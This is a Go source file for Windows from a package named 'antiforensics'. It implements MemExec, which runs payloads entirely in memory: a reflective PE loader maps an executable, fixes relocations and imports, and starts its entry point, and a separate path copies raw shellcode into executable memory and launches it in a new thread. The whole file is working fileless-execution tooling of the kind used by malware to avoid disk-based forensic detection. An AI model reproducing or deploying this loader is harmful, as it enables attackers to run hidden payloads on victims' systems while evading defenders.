//go:build windows

package antiforensics

import (
	"encoding/binary"
	"fmt"
	"syscall"
	"unsafe"
)

// MemExec runs a payload from memory without writing it to disk.
//
// Two distinct paths are used because NtCreateSection(SEC_IMAGE) cannot map
// an arbitrary in-memory buffer:
//   - payload starting with "MZ" is parsed and mapped as a PE image
//     (headers, sections, base relocations, imports), then its entry point is
//     started with CreateThread;
//   - anything else is treated as position-independent shellcode and copied
//     into a PAGE_EXECUTE_READWRITE allocation, then started with CreateThread.
func MemExec(payload []byte) (uintptr, error) {
	if len(payload) == 0 {
		return 0, fmt.Errorf("MemExec: empty payload")
	}
	if len(payload) >= 2 && payload[0] == 'M' && payload[1] == 'Z' {
		return memExecPE(payload)
	}
	return memExecShellcode(payload)
}

func memExecShellcode(sc []byte) (uintptr, error) {
	mem, _, verr := procVirtualAlloc.Call(0, uintptr(len(sc)), memCommit|memReserve, syscall.PAGE_EXECUTE_READWRITE)
	if mem == 0 {
		return 0, fmt.Errorf("MemExec: VirtualAlloc(%d): %v", len(sc), verr)
	}
	copy(codeBytes(mem, len(sc)), sc)
	cur, _, _ := procGetCurrentProcess.Call()
	procFlushInstructionCache.Call(cur, mem, uintptr(len(sc)))
	var tid uint32
	h, _, terr := procCreateThread.Call(0, 0, mem, 0, 0, uintptr(unsafe.Pointer(&tid)))
	if h == 0 {
		return 0, fmt.Errorf("MemExec: CreateThread(shellcode): %v", terr)
	}
	syscall.CloseHandle(syscall.Handle(h))
	return mem, nil
}

func peCString(base uintptr, rva uint32, limit int) string {
	if rva == 0 {
		return ""
	}
	out := make([]byte, 0, 32)
	for i := 0; i < limit; i++ {
		b := *(*byte)(addrToPtr(base + uintptr(rva) + uintptr(i)))
		if b == 0 {
			break
		}
		out = append(out, b)
	}
	return string(out)
}

// memExecPE maps a PE32+ image into memory, applies base relocations when the
// preferred ImageBase is unavailable, resolves imports, and starts the entry
// point in a new thread. It returns the mapped image base.
func memExecPE(pe []byte) (uintptr, error) {
	if len(pe) < 0x40 {
		return 0, fmt.Errorf("MemExec: PE too small")
	}
	read32 := func(off int) (uint32, bool) {
		if off < 0 || off+4 > len(pe) {
			return 0, false
		}
		return binary.LittleEndian.Uint32(pe[off:]), true
	}
	read16 := func(off int) (uint16, bool) {
		if off < 0 || off+2 > len(pe) {
			return 0, false
		}
		return binary.LittleEndian.Uint16(pe[off:]), true
	}
	read64 := func(off int) (uint64, bool) {
		if off < 0 || off+8 > len(pe) {
			return 0, false
		}
		return binary.LittleEndian.Uint64(pe[off:]), true
	}

	eLfanew, _ := read32(0x3C)
	nt := int(eLfanew)
	if nt < 0 || nt+24 > len(pe) || string(pe[nt:nt+4]) != "PE\x00\x00" {
		return 0, fmt.Errorf("MemExec: bad PE signature")
	}
	numSections, _ := read16(nt + 6)
	sizeOpt, _ := read16(nt + 20)
	opt := nt + 24
	magic, _ := read16(opt)
	if magic != 0x20B {
		return 0, fmt.Errorf("MemExec: only PE32+ is supported (magic=0x%x)", magic)
	}
	entryRVA, _ := read32(opt + 16)
	imageBase, _ := read64(opt + 24)
	sizeOfImage, _ := read32(opt + 56)
	sizeOfHeaders, _ := read32(opt + 60)
	numDirs, _ := read32(opt + 108)
	if sizeOfImage == 0 || int(sizeOfImage) < len(pe) {
		return 0, fmt.Errorf("MemExec: invalid SizeOfImage 0x%x", sizeOfImage)
	}

	// Reserve the image. Prefer the preferred base so relocations can be skipped.
	var base uintptr
	if imageBase != 0 && imageBase < 0x7FFFFFFF0000 {
		base, _, _ = procVirtualAlloc.Call(uintptr(imageBase), uintptr(sizeOfImage), memCommit|memReserve, syscall.PAGE_EXECUTE_READWRITE)
	}
	if base == 0 {
		base, _, _ = procVirtualAlloc.Call(0, uintptr(sizeOfImage), memCommit|memReserve, syscall.PAGE_EXECUTE_READWRITE)
	}
	if base == 0 {
		return 0, fmt.Errorf("MemExec: VirtualAlloc(0x%x) failed", sizeOfImage)
	}

	// Headers.
	hdr := int(sizeOfHeaders)
	if hdr > len(pe) {
		hdr = len(pe)
	}
	if hdr > int(sizeOfImage) {
		hdr = int(sizeOfImage)
	}
	copy(codeBytes(base, hdr), pe[:hdr])

	// Sections.
	secTable := opt + int(sizeOpt)
	for i := 0; i < int(numSections); i++ {
		sh := secTable + i*40
		if sh+40 > len(pe) {
			break
		}
		vsize, _ := read32(sh + 8)
		va, _ := read32(sh + 12)
		rawSize, _ := read32(sh + 16)
		rawPtr, _ := read32(sh + 20)
		if rawSize == 0 || rawPtr == 0 {
			continue
		}
		if uint64(rawPtr)+uint64(rawSize) > uint64(len(pe)) {
			return 0, fmt.Errorf("MemExec: section %d raw data out of bounds", i)
		}
		if uint64(va)+uint64(rawSize) > uint64(sizeOfImage) {
			return 0, fmt.Errorf("MemExec: section %d virtual range out of bounds", i)
		}
		copy(codeBytes(base+uintptr(va), int(rawSize)), pe[rawPtr:rawPtr+rawSize])
		_ = vsize
	}

	// Base relocations (IMAGE_DIRECTORY_ENTRY_BASERELOC = 5).
	delta := int64(base) - int64(imageBase)
	if delta != 0 && numDirs > 5 {
		relRVA, _ := read32(opt + 112 + 5*8)
		relSize, _ := read32(opt + 112 + 5*8 + 4)
		if relRVA != 0 && relSize != 0 {
			if err := applyRelocations(base, relRVA, relSize, delta, sizeOfImage); err != nil {
				return 0, err
			}
		}
	}

	// Imports (IMAGE_DIRECTORY_ENTRY_IMPORT = 1).
	if numDirs > 1 {
		impRVA, _ := read32(opt + 112 + 1*8)
		if impRVA != 0 {
			if err := resolveImports(base, impRVA, sizeOfImage); err != nil {
				return 0, err
			}
		}
	}

	cur, _, _ := procGetCurrentProcess.Call()
	procFlushInstructionCache.Call(cur, base, uintptr(sizeOfImage))

	if entryRVA == 0 {
		return base, nil // DLL / no entry point: caller owns the mapping
	}
	entry := base + uintptr(entryRVA)
	var tid uint32
	h, _, terr := procCreateThread.Call(0, 0, entry, 0, 0, uintptr(unsafe.Pointer(&tid)))
	if h == 0 {
		return 0, fmt.Errorf("MemExec: CreateThread(entry 0x%x): %v", entry, terr)
	}
	syscall.CloseHandle(syscall.Handle(h))
	return base, nil
}

func applyRelocations(base uintptr, relRVA, relSize uint32, delta int64, sizeOfImage uint32) error {
	if uint64(relRVA)+uint64(relSize) > uint64(sizeOfImage) {
		return fmt.Errorf("MemExec: relocation directory out of bounds")
	}
	off := uintptr(relRVA)
	end := uintptr(relRVA) + uintptr(relSize)
	for off+8 <= end {
		pageRVA := *(*uint32)(addrToPtr(base + off))
		blockSize := *(*uint32)(addrToPtr(base + off + 4))
		if blockSize < 8 || off+uintptr(blockSize) > end {
			break
		}
		entries := (blockSize - 8) / 2
		for i := uint32(0); i < entries; i++ {
			e := *(*uint16)(addrToPtr(base + off + 8 + uintptr(i)*2))
			typ := e >> 12
			ofs := e & 0x0FFF
			target := uintptr(pageRVA) + uintptr(ofs)
			if target+8 > uintptr(sizeOfImage) {
				continue
			}
			if typ == 10 { // IMAGE_REL_BASED_DIR64
				p := (*uint64)(addrToPtr(base + target))
				*p = uint64(int64(*p) + delta)
			}
		}
		off += uintptr(blockSize)
	}
	return nil
}

func resolveImports(base uintptr, impRVA, sizeOfImage uint32) error {
	off := uintptr(impRVA)
	for i := 0; i < 512; i++ {
		if off+20 > uintptr(sizeOfImage) {
			return fmt.Errorf("MemExec: import directory out of bounds")
		}
		oft := *(*uint32)(addrToPtr(base + off))
		nameRVA := *(*uint32)(addrToPtr(base + off + 12))
		ft := *(*uint32)(addrToPtr(base + off + 16))
		if oft == 0 && nameRVA == 0 && ft == 0 {
			break
		}
		if nameRVA == 0 || ft == 0 {
			return fmt.Errorf("MemExec: malformed import descriptor")
		}
		dll := peCString(base, nameRVA, 256)
		dllPtr, err := syscall.BytePtrFromString(dll)
		if err != nil {
			return err
		}
		hMod, _, lerr := procLoadLibraryA.Call(uintptr(unsafe.Pointer(dllPtr)))
		if hMod == 0 {
			return fmt.Errorf("MemExec: LoadLibraryA(%q): %v", dll, lerr)
		}
		thunkRVA := oft
		if thunkRVA == 0 {
			thunkRVA = ft
		}
		for j := uintptr(0); j < 65536; j++ {
			tAddr := base + uintptr(thunkRVA) + j*8
			if uintptr(thunkRVA)+j*8+8 > uintptr(sizeOfImage) {
				return fmt.Errorf("MemExec: thunk table out of bounds")
			}
			thunk := *(*uint64)(addrToPtr(tAddr))
			if thunk == 0 {
				break
			}
			var proc uintptr
			if thunk&(1<<63) != 0 {
				ordinal := uintptr(thunk & 0xFFFF)
				proc, _, _ = procGetProcAddress.Call(hMod, ordinal)
			} else {
				nameOff := uintptr(uint32(thunk&0x7FFFFFFF)) + 2 // skip hint
				procName := peCString(base, uint32(nameOff), 256)
				p, err := syscall.BytePtrFromString(procName)
				if err != nil {
					return err
				}
				proc, _, _ = procGetProcAddress.Call(hMod, uintptr(unsafe.Pointer(p)))
			}
			if proc == 0 {
				return fmt.Errorf("MemExec: unresolved import %q thunk %d", dll, j)
			}
			iatAddr := base + uintptr(ft) + j*8
			if iatAddr+8 > base+uintptr(sizeOfImage) {
				return fmt.Errorf("MemExec: IAT out of bounds")
			}
			*(*uint64)(addrToPtr(iatAddr)) = uint64(proc)
		}
		off += 20
	}
	return nil
}
